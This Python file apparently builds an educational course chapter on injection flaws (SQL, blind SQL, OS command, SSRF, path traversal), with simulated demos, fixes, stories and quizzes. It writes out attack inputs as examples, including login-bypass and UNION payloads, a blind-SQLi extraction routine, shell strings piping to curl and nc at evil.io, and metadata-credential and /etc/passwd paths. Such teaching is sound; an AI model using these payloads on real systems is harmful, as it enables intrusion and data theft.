# Application Security 1.2: injection. Checked against rain.forest.puppy, NT Web Technology Vulnerabilities (Phrack
# 54, 1998), the OWASP SQL Injection, Query Parameterization, OS Command Injection, SSRF and Path Traversal cheat
# sheets, MITRE CWE-89, CWE-78, CWE-918 and CWE-22, the SQLite documentation, the Python subprocess, shlex and
# ipaddress documentation, US DOJ filings on Heartland (2009) and Capital One (2019), the UK ICO TalkTalk penalty
# notice (2016), NVD entries for CVE-2014-6271 and CVE-2021-41773, and AWS documentation on IMDSv2.
from cvkit import Kit, fx, fxs, ladder, scene, note, deep, table, steps, viz, eq
from coreaikit import wwh, versus, recap, src
from pykit import chapter, run, local, files, grow, show, term
from cykit import talk, safe, attack

chapter('cy-injection')
K = Kit()

K.code('sqli_demo', r'''
# SQL injection on an in-memory SQLite database, and the fix: parameterised queries
import sqlite3

db = sqlite3.connect(":memory:")
db.executescript("""
CREATE TABLE users (id INTEGER, name TEXT, password_hash TEXT, role TEXT);
INSERT INTO users VALUES (1, 'alice', 'h_7f3a', 'admin'), (2, 'bob', 'h_91cc', 'user');
CREATE TABLE cards (owner TEXT, number TEXT);
INSERT INTO cards VALUES ('alice', '4111-1111-1111-1111'), ('bob', '5500-0000-0000-0004');
""")

def login_buggy(name, pw_hash):
    sql = f"SELECT name, role FROM users WHERE name = '{name}' AND password_hash = '{pw_hash}'"
    print("   SQL:", sql)
    return db.execute(sql).fetchall()

def login_safe(name, pw_hash):
    sql = "SELECT name, role FROM users WHERE name = ? AND password_hash = ?"
    return db.execute(sql, (name, pw_hash)).fetchall()      # data is sent apart from the query

print("1. normal login:")
print("  ", login_buggy("bob", "h_91cc"))
print("2. attacker types  alice' --  as the user name and anything as the password:")
print("  ", login_buggy("alice' --", "x"), " <- logged in as admin without a password")
print("3. attacker types  ' OR '1'='1  in both boxes:")
print("  ", login_buggy("' OR '1'='1", "' OR '1'='1"), " <- every row")

def search_buggy(term):
    sql = f"SELECT name FROM users WHERE name LIKE '%{term}%'"
    return db.execute(sql).fetchall()

print("4. UNION attack on a search box reads another table:")
print("  ", search_buggy("zzz' UNION SELECT owner || ': ' || number FROM cards --"))
print("5. the same inputs against the parameterised version:")
print("  ", login_safe("alice' --", "x"), login_safe("' OR '1'='1", "' OR '1'='1"), "<- treated as plain text, no match")
''', long=True)

K.code('blind_sqli', r'''
# Blind SQL injection: the page only says "found" or "not found", yet a secret leaks one character at a time.
# Binary search on character codes needs about log2(95) = 6.6 questions per printable character.
import math, sqlite3

db = sqlite3.connect(":memory:")
db.executescript("CREATE TABLE users (name TEXT, token TEXT); INSERT INTO users VALUES ('admin', 'K9#qz');")
questions = 0

def page_says_found(injected):                    # the only thing the attacker sees: True or False
    global questions
    questions += 1
    sql = f"SELECT 1 FROM users WHERE name = 'nobody' OR ({injected})"
    return bool(db.execute(sql).fetchall())

def leak_char(pos):
    lo, hi = 32, 126                              # printable ASCII
    while lo < hi:
        mid = (lo + hi) // 2
        if page_says_found(f"unicode(substr((SELECT token FROM users WHERE name='admin'), {pos}, 1)) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

length = next(n for n in range(1, 50) if page_says_found(f"length((SELECT token FROM users WHERE name='admin')) = {n}"))
print("token length found after", questions, "questions:", length)
secret = ""
for pos in range(1, length + 1):
    secret += leak_char(pos)
    print(f"after {questions:3} questions: {secret}")
print(f"binary search: about {math.ceil(math.log2(95))} questions per character, linear guessing up to 95")
''', long=True)

K.code('command_injection', r'''
# OS command injection: why building a shell command from user input is dangerous. Nothing is executed here,
# the program only shows how a shell would split the text into commands.
import ipaddress, shlex

def as_shell_sees_it(command_text):
    lexer = shlex.shlex(command_text, posix=True, punctuation_chars=";&|")
    commands, current = [], []
    for token in lexer:
        if token in (";", "&&", "||", "|", "&"):
            commands.append(current); current = []
        else:
            current.append(token)
    commands.append(current)
    return [c for c in commands if c]

for user_input in ["8.8.8.8", "8.8.8.8; cat /etc/passwd", "8.8.8.8 && curl evil.io/x.sh | sh"]:
    text = "ping -c 1 " + user_input                       # the bug: string concatenation into a shell
    print(f"input {user_input!r}")
    for i, cmd in enumerate(as_shell_sees_it(text), 1):
        print(f"   command {i}: {cmd}")

# Fix 1: validate strictly against what you expect (an IP address)
def valid_ip(text):
    try:
        ipaddress.ip_address(text)
        return True
    except ValueError:
        return False

# Fix 2: pass an argument list and never use a shell: subprocess.run(["ping", "-c", "1", ip], shell=False)
for user_input in ["8.8.8.8", "8.8.8.8; cat /etc/passwd"]:
    if valid_ip(user_input):
        print("safe argument list:", ["ping", "-c", "1", user_input])
    else:
        print("rejected:", repr(user_input))
print("if a shell is unavoidable, quote:", "ping -c 1 " + shlex.quote("8.8.8.8; cat /etc/passwd"))
''', long=True)

K.code('ssrf_guard', r'''
# Server side request forgery (SSRF): a "fetch this URL for me" feature can be aimed at internal addresses,
# such as the cloud metadata service at 169.254.169.254. DNS is a dictionary here, nothing is fetched.
import ipaddress
from urllib.parse import urlsplit

FAKE_DNS = {"images.example.org": "93.184.216.34", "internal.corp": "10.0.0.12", "sneaky.example.net": "127.0.0.1"}

def resolve(host):
    try:
        return ipaddress.ip_address(host)              # already an address (also handles IPv6)
    except ValueError:
        pass
    if host.isdigit():                                 # browsers and libraries accept 2130706433 for 127.0.0.1
        return ipaddress.ip_address(int(host))
    return ipaddress.ip_address(FAKE_DNS.get(host, "0.0.0.0"))

def allowed(url):
    u = urlsplit(url)
    if u.scheme not in ("http", "https"):
        return False, "scheme " + u.scheme
    ip = resolve(u.hostname)
    if ip.version == 6 and ip.ipv4_mapped:             # ::ffff:127.0.0.1 is really 127.0.0.1
        ip = ip.ipv4_mapped
    if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_unspecified or ip.is_reserved:
        return False, f"{ip} is internal"
    return True, str(ip)

urls = [
    "https://images.example.org/cat.png",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://internal.corp/admin",
    "http://sneaky.example.net/",                       # public name, private address
    "http://2130706433/",                               # 127.0.0.1 written as one number
    "http://[::ffff:127.0.0.1]/",
    "file:///etc/passwd",
]
for url in urls:
    ok, why = allowed(url)
    print(f"{'ALLOW' if ok else 'BLOCK'}  {url:66} {why}")
print("Also: connect to the address you checked (not a fresh lookup), and do not follow redirects blindly.")
''', long=True)

K.code('path_traversal', r'''
# Path traversal: "../" in a file name escapes the folder the app meant to serve
import posixpath

BASE = "/srv/app/uploads"

def open_buggy(name):
    return posixpath.join(BASE, name)                   # just glues the strings together

def open_safe(name):
    full = posixpath.normpath(posixpath.join(BASE, name))
    if posixpath.commonpath([full, BASE]) != BASE:      # must still be inside BASE after resolving ".."
        return None
    return full

for name in ["report.pdf", "../../../etc/passwd", "photos/../report.pdf", "/etc/shadow", "photos/../../../app/secret.key"]:
    print(f"{name:32} buggy -> {posixpath.normpath(open_buggy(name)):28} safe -> {open_safe(name)}")
''', long=True)

K.lesson('idea', 'Injection: when data is read as code', f'''
<h3>&ldquo;And underneath: We love you&rdquo;</h3>
<p>A family orders a cake by telephone. &ldquo;Please write on it: Happy Birthday Anna. And underneath: We love you.&rdquo; On Saturday the box is opened. On the cake, in beautiful pink icing, it says: &ldquo;Happy Birthday Anna and underneath we love you&rdquo;.</p>
<p>The confectioner did nothing wrong. She wrote down what she heard. In one sentence there were two different things: what is to be on the cake, and what she is to do. She could not keep them apart.</p>
<p>This is injection. A program gets a sentence in which orders and contents are mixed. Usually this is harmless, just like the cake. But the other way round it is dangerous: when something that was meant as contents is suddenly understood as an order.</p>
{wwh('<b>Injection</b> happens when untrusted input is put into a command, query or path in a way that lets the input change the command’s structure instead of only filling in a value.',
     'An injection often gives the attacker the full power of the interpreter behind the app: every row of the database, any shell command, any file, or any address the server can reach.',
     'Never build commands by string concatenation. Use parameterised queries, argument lists without a shell, allow lists of expected values, path checks after normalising, and address checks after resolving. Run with least privilege so a mistake is contained.')}
<h3>The same mistake in seven languages</h3>
<p>A program often talks to others: to a database, to the operating system, to another server, to the browser. Each of them has a language of its own, and in every language there are signs that mean something. If you put together a sentence out of your own words and somebody else&rsquo;s, the foreign words can contain such signs.</p>
{table(['Injection type', 'Interpreter', 'Dangerous characters', 'Main fix', 'CWE'], [
    ['SQL injection', 'Database', "<code>' \" ; -- /* */</code>", 'Parameterised queries', 'CWE-89'],
    ['OS command injection', 'Shell', '<code>; &amp; | ` $( )</code> and newline', 'Argument list, no shell, allow lists', 'CWE-78'],
    ['Path traversal', 'File system', '../ and absolute paths', 'Normalise then check the base folder', 'CWE-22'],
    ['SSRF', 'The server’s own HTTP client', 'Internal hosts, odd IP forms, redirects', 'Resolve and block internal ranges, allow lists', 'CWE-918'],
    ['XSS (next chapter)', 'The browser', '&lt; &gt; &quot; and javascript:', 'Context aware output encoding, CSP', 'CWE-79'],
    ['Template injection', 'Template engine', '{{{{ }}}} and engine syntax', 'Never let users write templates', 'CWE-1336'],
    ['Log4Shell style lookups', 'Logging library', '${{jndi:...}}', 'Patch, disable lookups', 'CWE-917']])}
<h3>Read the fourth column</h3>
<p>The remedy in it is always the same, only with different names: hand over order and contents separately. On the form of the confectioner&rsquo;s there are two fields today. &ldquo;Text on the cake&rdquo; and &ldquo;Instructions for the kitchen&rdquo;. Whatever somebody writes into the first field gets onto the cake. Even if it says &ldquo;Please add candles&rdquo;.</p>
{safe('All databases, shells and networks on this page are simulations inside Python: an in memory SQLite database, a text splitter that shows what a shell would do, and a dictionary instead of DNS. Practise on DVWA, OWASP Juice Shop or PortSwigger Web Security Academy labs, never on real sites.')}
{src('rain.forest.puppy (Jeff Forristal), NT Web Technology Vulnerabilities, Phrack 54 (1998), OWASP SQL Injection Prevention, Query Parameterization, OS Command Injection Defense, SSRF Prevention and Path Traversal pages, MITRE CWE-89, CWE-78, CWE-918, CWE-22, CWE-502, US DOJ press releases on Albert Gonzalez (2009 and 2010) and Paige Thompson (2019 and 2022), UK ICO penalty notice to TalkTalk (2016), NVD CVE-2014-6271 (Shellshock), CVE-2021-41773 (Apache path traversal), CVE-2023-34362 (MOVEit), AWS documentation on IMDSv2 (2019), Python documentation for sqlite3, subprocess, shlex and ipaddress.')}
''', kw=['injection', 'code versus data', 'SQL injection', 'command injection', 'path traversal', 'SSRF', 'template injection', 'Phrack', 'rain.forest.puppy', 'Heartland', 'Albert Gonzalez', 'TalkTalk', 'MOVEit'])

K.lesson('sqli', 'SQL injection and parameterised queries', f'''
<h3>Mr D&rsquo;Angelo cannot log in</h3>
<p>Databases are asked questions in a language that is called SQL. &ldquo;Give me the row in which the name is &rsquo;Rossi&rsquo;.&rdquo; The name stands between two apostrophes, so that the database knows where it begins and where it ends.</p>
<p>Now somebody comes whose name is D&rsquo;Angelo. The program puts his name in the middle, and it now says: the name is <code>'D'Angelo'</code>. The database reads the first apostrophe: a name begins. Then a D. Then another apostrophe: the name is over. And then there is <code>Angelo'</code>, and it does not know what that is supposed to mean. There is an error message.</p>
<p>Mr D&rsquo;Angelo has not attacked anybody. He has a perfectly ordinary name. But he has shown that his name does not stay in the field meant for it. And if one letter can get out, whole sentences can.</p>
{viz('cysqli')}
<h3>What the animation shows</h3>
<p>It shows what happens when what gets out is not half a surname, but a meaningful continuation of the question. In the middle there are small coloured tiles. This is how the database sees the sentence. Watch which part it regards as a name and which as an order. The end of the question, in which the password is checked, is suddenly only a remark.</p>
<p>Then switch at the bottom to &ldquo;parameterised query&rdquo;. The same input, the same characters. But now the whole thing lies in a single tile. The database first received the question, with a gap in it. It read it, understood it and closed it. Only then does the content for the gap come. Whatever it says, the question no longer changes.</p>
{run('sqli_demo')}
<h3>Five parts</h3>
<p>Part 1 is a normal login. Parts 2 to 4 show what the wrong way of building leads to: in without a password, all the rows at once, and in part 4 even the contents of quite a different table. In part 5 the very same inputs go to the repaired version. Two empty brackets. &ldquo;Treated as plain text, no match.&rdquo; There just is no person with such an odd name.</p>
<p>The repair is one line. It is not longer than the wrong version. In 2008 about 130 million card numbers were stolen because it was missing somewhere.</p>
{fxs(fx('Why OR 1=1 returns everything', 'WHERE a OR TRUE &equiv; TRUE', 'AND binds tighter than OR, so the injected OR makes the whole condition true for every row.', key=True),
     fx('UNION rule', 'columns(query 1) = columns(query 2)', 'Attackers first find the column count, for example with ORDER BY n until an error appears.'))}
{attack([
    ['Close the string with a quote and comment out the rest', 'Parameterised queries for every value'],
    ['UNION SELECT from other tables', 'Least privilege database user that can read only what the page needs'],
    ['Stacked queries to modify data', 'Drivers that run one statement per call, no admin rights for the app user'],
    ['Error messages that reveal table names', 'Generic error pages, detailed errors only in server logs'],
    ['Encoding tricks to beat hand written escaping', 'Do not escape by hand, and add allow lists for things like column names in ORDER BY']])}
<h3>The second lock</h3>
<p>Look at the second row in the box. The database user with which the website works should only be allowed to do what the website needs. The page that shows opening hours does not need to be able to read card numbers. If the first lock fails, there is nothing in the room.</p>
{note('Placeholders work for values only. Table names, column names and sort directions cannot be parameters, so check them against a fixed allow list in code.')}
''', kw=['SQL injection', 'SQLi', 'parameterised query', 'prepared statement', 'UNION attack', 'tautology', 'comment injection', 'stacked queries', 'ORM', 'escaping', 'least privilege', 'Bobby Tables'])

K.lesson('blind', 'Blind SQL injection: leaking data one bit at a time', f'''
<h3>Higher, lower</h3>
<p>Children play this game: I am thinking of a number between 1 and 100. &ldquo;Is it more than 50?&rdquo; &ldquo;Yes.&rdquo; &ldquo;More than 75?&rdquo; &ldquo;No.&rdquo; After seven questions at most you have it, although each answer consists of just one word.</p>
<p>Some people say about their website: &ldquo;Even if there is a gap, you do not see anything. There is no error message, only &rsquo;found&rsquo; or &rsquo;not found&rsquo;.&rdquo; But &ldquo;found&rdquo; and &ldquo;not found&rdquo; are exactly &ldquo;yes&rdquo; and &ldquo;no&rdquo;. Whoever can ask a question to which the answer is yes or no can find out everything. It just takes a little longer.</p>
{viz('cyblind')}
<h3>Seven questions for one character</h3>
<p>There are 95 characters that you can type. The animation halves each time: 95, 48, 24, 12, 6, 3, 2, 1. Choose the last character in the list, and it needs only six. It is never more than seven.</p>
{run('blind_sqli')}
<p>First it finds out in five questions that the secret has 5 characters. Then come seven per character. After 40 questions everything is there. If you tried every character one after the other, it would have been up to 95 per place.</p>
{fxs(fx('Questions per character', 'q = &lceil;log<sub>2</sub> n&rceil;', 'n = 95 printable characters: &lceil;6.57&rceil; = 7. Bytes 0 to 255: 8.', key=True),
     fx('Questions for a secret', 'Q &asymp; L &times; &lceil;log<sub>2</sub> n&rceil; + (questions to find L)', 'A 32 character token: about 32 &times; 7 = 224 requests.', key=True),
     fx('Time based cost', 'T &asymp; Q &times; (delay &times; P(true) + normal time)', '224 questions, half of them true with a 5 s delay: about 560 s plus normal time.'))}
{deep('Information theory view', '<p>Each yes or no answer gives at most one bit. A secret with H bits of entropy needs at least H answers on average, whatever the method. A random 32 character token over 95 symbols holds 32 &times; log<sub>2</sub> 95 &asymp; 210 bits, so binary search, at 224 questions, is close to the best possible. Out of band techniques, such as making the database send a DNS lookup that carries data, can leak many bits per request.</p>')}
<h3>What follows from this for you</h3>
<p>Hiding error messages is right, but it is not a repair. It is a curtain in front of the hole. The first formula in the box shows how little the curtain is worth: 224 questions for a long secret, a matter of seconds.</p>
<p>It does have one advantage: somebody who asks 224 almost identical questions within a minute makes a noise. In the log this looks like nothing a human being would do. So a curtain and somebody who listens. And above all, close the hole.</p>
''', kw=['blind SQL injection', 'boolean based', 'time based', 'SLEEP', 'binary search', 'sqlmap', 'out of band', 'information leakage', 'WAF'])

K.lesson('command', 'OS command injection', f'''
<h3>The note for the student helper</h3>
<p>A family has a student who does small errands. In the morning there is a list in the kitchen, and she works through it line by line. One day the grandfather is asked: &ldquo;What do we need from the shop?&rdquo; He writes on the list himself: &ldquo;Milk&rdquo;. Then he adds a new line: &ldquo;And bring my car to the garage.&rdquo; When the father comes home, the car is gone. He only wanted to know what they needed from the shop.</p>
<p>The operating system has such a helper too, the shell. It gets a line of text and does what it says. And it knows signs which mean: &ldquo;Now comes the next errand.&rdquo;</p>
{table(['Shell character', 'Meaning', 'Example'], [
    ['<code>;</code>', 'Run the next command after this one', '<code>8.8.8.8; id</code>'],
    ['&amp;&amp;', 'Run the next if this one succeeds', '8.8.8.8 &amp;&amp; id'],
    ['||', 'Run the next if this one fails', 'x || id'],
    ['|', 'Pipe output into another program', '8.8.8.8 | nc evil.io 4444'],
    ['`cmd` or $(cmd)', 'Run cmd and paste its output', '$(whoami)'],
    ['newline', 'Ends a command, like <code>;</code>', '8.8.8.8%0aid in a URL']])}
<h3>Where does this happen</h3>
<p>For example on a page on which you can check whether a computer is reachable. You type in an address, and the page puts together a line from it: &ldquo;ping, and then what was typed in&rdquo;. If somebody types only an address, everything is fine. The column &ldquo;Meaning&rdquo; in the table shows how many ways there are to add a second line.</p>
{run('command_injection')}
<p>The program does not run anything. It only shows how the helper would divide up the line. With the first input there is one errand. With the second there are two. With the third there are three. Nobody planned these errands. They were in the field for the address.</p>
<h3>Two repairs, one after the other</h3>
<p>At the bottom you see first the better one: the program no longer gives the helper a text, but a list with finished envelopes. &ldquo;Errand: ping. First envelope: -c. Second: 1. Third: the address.&rdquo; Whatever is in the third envelope is an address, and if it is not one, there is an error message. No new line can come out of an envelope.</p>
<p>The second is checking beforehand: does this look like an address? If not, it is rejected at the door. Do both. The first removes the mistake, the second catches nonsense.</p>
{versus('Three ways to run a program from Python', ['', 'os.system(text)', 'subprocess.run(text, shell=True)', 'subprocess.run([args], shell=False)'], [
    ['Uses a shell', 'Yes', 'Yes', 'No'],
    ['Special characters active', 'Yes', 'Yes', 'No, each list item is one argument'],
    ['Injection risk with user input', 'High', 'High', 'Very low (watch for arguments starting with -)'],
    ['Use it for', 'Avoid', 'Fixed commands only', 'Anything with user input']],
    'Use an argument list without a shell, and validate inputs. If a shell cannot be avoided, wrap every value with shlex.quote.')}
''', kw=['command injection', 'OS command injection', 'shell metacharacters', 'Shellshock', 'CVE-2014-6271', 'subprocess', 'shell=False', 'shlex.quote', 'allow list', 'CWE-78'])

K.lesson('ssrf', 'Server side request forgery and the cloud metadata service', f'''
<h3>The page boy in the hotel</h3>
<p>In a big hotel there is a page boy in uniform. Guests can send him: &ldquo;Please fetch me the newspaper from the kiosk.&rdquo; He goes. With his uniform he gets in everywhere: the kitchen, the office, the room with the safe. One day a guest says: &ldquo;Please fetch me the envelope from the desk in the office.&rdquo; The guest would never get into the office. The page boy goes, takes the envelope and brings it upstairs on a silver tray.</p>
<p>Many websites have such a page boy. &ldquo;Give us the address of a picture, and we will show a preview.&rdquo; The server sets off and fetches it. But the server stands inside the building, behind the firewall. There are doors that it can reach and nobody else can.</p>
{viz('cyssrf')}
<h3>The envelope in the cloud</h3>
<p>In the cloud each rented machine has a special address where it can ask who it is, and it gets a key of its own there. Only the machine itself can ask. In the animation the page boy is sent there, and he brings the key along as a &ldquo;picture&rdquo;.</p>
<p>In 2019 data about 106 million bank customers was lost in a chain of events in which this was one link.</p>
<p>Now turn on the check. Before he sets off, the page boy looks at where the address really leads. Inside our own building? Then he stays where he is.</p>
{table(['Address range', 'What it is', 'Why block it'], [
    ['127.0.0.0/8, ::1', 'Loopback, the server itself', 'Local admin and debug services'],
    ['10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16', 'Private networks (RFC 1918)', 'Internal services'],
    ['169.254.0.0/16', 'Link local, includes 169.254.169.254', 'Cloud metadata and credentials'],
    ['fc00::/7, fe80::/10', 'IPv6 private and link local', 'Same reasons, often forgotten'],
    ['0.0.0.0', 'Unspecified', 'Often means this host']])}
<h3>Addresses in disguise</h3>
<p>A forgetful doorman has a list: &ldquo;Do not go to office 12.&rdquo; The guest says: &ldquo;To the room to the left of the lift on the first floor.&rdquo; That is office 12. It was not on the list.</p>
{run('ssrf_guard')}
<p>Go through the lines. The third is a name behind which there is an internal address. The fourth looks like a perfectly normal page on the internet and leads back to the machine itself. The fifth is a single long number, and it is the same machine again. That is why the program never compares the text. It first works out where the way leads and then decides.</p>
{fxs(fx('One number IPv4', 'n = a &middot; 2<sup>24</sup> + b &middot; 2<sup>16</sup> + c &middot; 2<sup>8</sup> + d', '127.0.0.1: 127 &times; 16777216 + 1 = 2130706433. Filters that match text miss it.', key=True))}
<p>The last sentence of the output is important too. If you check first and then ask again for the way, somebody could have moved the signpost in the meantime. So go to exactly the address you checked.</p>
''', kw=['SSRF', 'server side request forgery', 'cloud metadata', '169.254.169.254', 'IMDSv2', 'Capital One', 'DNS rebinding', 'redirects', 'RFC 1918', 'link local', 'allow list', 'CWE-918'])

K.lesson('paths', 'Path traversal, deserialisation and template injection', f'''
<h3>Two floors up and then left</h3>
<p>In an archive visitors may look at the folders on the table in the reading room. A visitor writes on the order slip: &ldquo;The folder that is on the table, then two floors up, second door, the red one.&rdquo; The assistant follows the description step by step. It led from the table out of the reading room, up to the director&rsquo;s office.</p>
<p>In file names there is a sign for &ldquo;one floor up&rdquo;, namely two dots. If a page takes a file name from outside and hangs it on to its own folder, somebody can walk out of the folder.</p>
{run('path_traversal')}
<p>Look at the two columns. The wrong way follows every description and ends up at <code>/etc/passwd</code>. The right way first works out where you would end up, and then asks: is this still inside the reading room? Look at the third line. There are two dots in there as well, and it is still allowed, because at the end you are standing in the right room. So it is not about forbidding the two dots. It is about looking at the destination.</p>
{steps('Safe file serving', [
    'Prefer an id: store files under random names and map ids to them in a database.',
    'If a name is needed, allow only a strict pattern, for example letters, digits, dash and one dot.',
    'Join with the base folder and normalise the result (resolve .. and symlinks).',
    'Check that the result is still inside the base folder.',
    'Run the app with a user that can read only that folder.'])}
<h3>The best one is at the top</h3>
<p>Do not let anybody describe a way at all. Visitors get numbers, and only the assistant knows on which shelf number 4471 is. This is better than any check, because there is nothing to check.</p>
<h3>Two relatives</h3>
<p>There are formats in which you do not only store data but also building instructions, and when you open the parcel, it assembles itself. If you open such a parcel from a stranger, you have carried out their instructions. That is why Python says in its own manual: never open a pickle file from an unknown source. And templates in which there are gaps to be filled in should be written by you, never by the visitors.</p>
{note('Python’s pickle documentation carries a warning: never unpickle data received from an untrusted or unauthenticated source. The same applies to yaml.load without SafeLoader, and to Java ObjectInputStream.')}
''', kw=['path traversal', 'directory traversal', 'dot dot slash', 'CVE-2021-41773', 'normpath', 'commonpath', 'insecure deserialisation', 'pickle', 'server side template injection', 'SSTI', 'Jinja2', 'CWE-22', 'CWE-502'])

K.lesson('versus', 'Injection defences compared', f'''
<h3>Five helpers, only one of whom repairs</h3>
<p>When asked about a remedy for injection, almost everybody first answers: &ldquo;Check the input.&rdquo; It is not wrong, but it is not the main thing. Mr D&rsquo;Angelo&rsquo;s name is a valid input. If you forbid the apostrophe, you have annoyed him and not repaired the mistake.</p>
{versus('Defences against injection', ['', 'Parameterised API', 'Allow list validation', 'Escaping or quoting', 'WAF', 'Least privilege'], [
    ['Idea', 'Send code and data separately', 'Accept only known good input', 'Neutralise special characters', 'Block known attack patterns in traffic', 'Limit what a successful attack can do'],
    ['Strength', 'Removes the bug class', 'Strong for simple fields', 'Fragile, depends on context', 'Easily bypassed by encoding', 'Contains damage'],
    ['Example', 'cursor.execute(sql, params)', 'ipaddress.ip_address(x)', 'shlex.quote(x)', 'ModSecurity with OWASP CRS', 'App DB user without DROP rights'],
    ['Role', 'First choice', 'Add on top', 'Last resort', 'Second layer, alerting', 'Always']],
    'Parameterise first, validate second, run with least privilege always, and treat a WAF as an alarm and a speed bump.')}
<p>In the row &ldquo;Role&rdquo; you can see the order. Two fields on the form come first. Then comes checking. Then, always, as few rights as possible. The filter in front of the building, the WAF, is a bouncer who knows a few faces. He gives you time on the day on which a new gap becomes known. Do not sleep behind him.</p>
''', kw=['comparison', 'input validation', 'WAF', 'ModSecurity', 'escaping', 'defence in depth'])

K.lesson('levels', 'From beginner to expert', f'''
<h3>Learning to read contracts</h3>
<p>At first you read a contract and understand the words. Later you notice where something has been left open. Even later you see that two harmless sentences together mean something that nobody wanted. In code there are the same three stages, and the third one takes years.</p>
{ladder(
    '<p>Know that typed input can attack a program, and that a site leaking passwords or card numbers often had an injection bug.</p>',
    '<p>SQL injection with comments, tautologies and UNION, parameterised queries, blind injection by binary search, command injection and argument lists, SSRF and address checks, path traversal.</p>',
    '<p>Test with Burp Suite and sqlmap in authorised engagements, review code for sinks such as raw queries and shell=True, defend cloud apps with IMDSv2 and egress rules, and write SAST rules.</p>',
    '<p>Taint analysis and program analysis for injection, grammar based fuzzing of parsers, SSRF in complex cloud graphs, and prompt injection against LLM applications, where the same code versus data confusion appears in natural language.</p>')}
{grow('Explain why a website must not trust typed input.',
      'Exploit and fix injection bugs in lab code.',
      'Find injection at scale with tools and analysis.')}
<p>By the way, the newest member of this family understands no computer language at all. If a language model reads an email in which it says &ldquo;Now do the following&rdquo;, it faces the confectioner&rsquo;s problem again: is this content or an order? For this there are not yet two separate fields. There is a separate subject about it on this site.</p>
''', kw=['beginner', 'expert', 'taint analysis', 'sqlmap', 'prompt injection', 'SAST'])

K.lesson('recap', 'Chapter summary', f'''
<h3>A second example: the summer courses in Urbino</h3>
<p class="story-note"><em>This story is made up to show the idea. The people in it are not real.</em></p>
<p>In an Italian town on a hill there are courses in paper making and bookbinding every summer. You register on a website. In April Chiara, who runs the office, gets a phone call. Paolo D&rsquo;Angelo has been trying to register for three days. Each time there is a white page with a strange line in English on which the word &ldquo;syntax&rdquo; appears.</p>
<p>Chiara tries it herself with her own name. It works. With his it does not. She notices the apostrophe and tells the man who built the page: &ldquo;Could you please allow apostrophes?&rdquo; He is about to write a line that simply deletes the character. Then he stops.</p>
<p>If the apostrophe can break the question, then the name is part of the question. He looks at the code. Eleven places where a sentence is put together from pieces. The registration, the search for courses, the login of the teachers. He pictures what somebody with less good intentions than Paolo would have been able to do in three years.</p>
<p>He rewrites the eleven places. It takes an afternoon. The question first, with a gap, then the content. In one place this does not work, because there the visitor chooses which column to sort by, and a column is not content. There he makes a short list: &ldquo;by date, by price, by name&rdquo;, and anything else is ignored.</p>
<p>And he looks at the database user. It was allowed to do everything, including deleting tables, because this had been the simplest thing at the time. Now it can read courses and write registrations.</p>
<p>In the evening Chiara rings Paolo D&rsquo;Angelo and registers him. As a thank you he gets the course at half price. He asks what for. &ldquo;For your surname,&rdquo; she says.</p>
<h3>A wrong belief: &ldquo;We simply filter out the dangerous characters&rdquo;</h3>
<p>It sounds sensible, and every generation of programmers has tried it. The trouble starts with the question which ones those are. For the database it is the apostrophe, for the shell the semicolon, for the browser the angle bracket, for the file system the dots. Then the same character comes in a different spelling, encoded, doubled. Then comes a list that is one character too short.</p>
<p>And on the other side there are people. Names have apostrophes, companies have an ampersand, and in a comment somebody may write <code>if a &lt; b</code>. A filter annoys the honest ones and only slows down the others. Two separate fields annoy nobody.</p>
<h3>What you should take with you</h3>
<ul><li>Injection means: content was read as an order.</li><li>The remedy is always the same: hand over the order and the content separately.</li><li>&ldquo;Found&rdquo; and &ldquo;not found&rdquo; are enough to read out everything. 7 questions per character.</li><li>A finished list of envelopes instead of a line of text for the shell.</li><li>If your server fetches something for others, look at where the way really leads, and not at what it says.</li><li>For file names what counts is the destination and not the dots. Even better are numbers.</li><li>An apostrophe that causes an error is a present. Take it seriously.</li></ul>
<p>Something for today: if you look after a website or a small program with a search field yourself, type in the name O&rsquo;Brien. Only that. If a page appears that says there is nothing, all is well. If an error message comes or a white page, then you have found something that you should repair this week. Do this only on your own pages.</p>
{recap([
    '<b>Injection</b>: input pasted into a command becomes code. First described for SQL in Phrack in 1998. Heartland, TalkTalk and MOVEit show the cost.',
    '<b>SQL injection</b>: quote plus comment, OR always true, UNION to read other tables. Fix: parameterised queries, allow lists for names, least privilege.',
    '<b>Blind injection</b>: one bit per request, binary search needs &lceil;log<sub>2</sub> 95&rceil; = 7 questions per character. Hiding errors is not a fix.',
    '<b>Command injection</b>: <code>; &amp;&amp; | $( )</code> in a shell. Fix: subprocess with a list and no shell, strict validation. Shellshock hid it inside bash.',
    '<b>SSRF</b>: the server fetches internal URLs, such as 169.254.169.254. Resolve, block internal ranges, pin the address, no redirects, IMDSv2. Capital One 2019.',
    '<b>Paths and objects</b>: normalise then check the base folder. Never unpickle untrusted data. Never let users write templates.'],
    'Next, Application Security 1.3: cross site scripting, request forgery and the content security policy.')}
{files('Three tasks: a parameterised login, binary search over a yes or no oracle, and a safe path check.')}
''', kw=['summary', 'recap'])

K.quiz('e', 'What is the root cause of every injection bug?', ['Slow servers', 'User input is pasted into a command so it can change the command itself', 'Weak passwords', 'Missing HTTPS'], 1, 'Data becomes code.', 'Keep code and data apart.')
K.quiz('e', 'The main defence against SQL injection is', ['Hiding error messages', 'Parameterised queries (prepared statements)', 'Using a long password', 'Blocking the word SELECT'], 1, 'Placeholders.', 'The database parses the query before it sees the values.')
K.quiz('e', 'In a SQL login, what does typing alice\' -- as the user name do?', ['Nothing', 'Closes the string and comments out the password check', 'Deletes alice', 'Encrypts the query'], 1, 'Comment.', '-- starts a comment in SQL.')
K.quiz('e', 'Which address is the cloud metadata service on AWS, Azure and Google Cloud?', ['8.8.8.8', '169.254.169.254', '127.0.0.1', '192.168.1.1'], 1, 'Link local.', 'It can hand out the machine’s credentials.')
K.quiz('m', 'Why is subprocess.run(["ping", "-c", "1", ip]) safer than os.system("ping -c 1 " + ip)?', ['It is faster', 'No shell is used, so <code>;</code> and <code>|</code> are ordinary characters inside one argument', 'It encrypts', 'It checks the IP'], 1, 'No shell.', 'Still validate the input.')
K.quiz('m', 'A page shows only "found" or "not found". Can it still leak a password through SQL injection?', ['No', 'Yes, by blind injection: one bit per request, binary search per character', 'Only with errors', 'Only on MySQL'], 1, 'Blind.', 'Time based variants work even without a visible difference.')
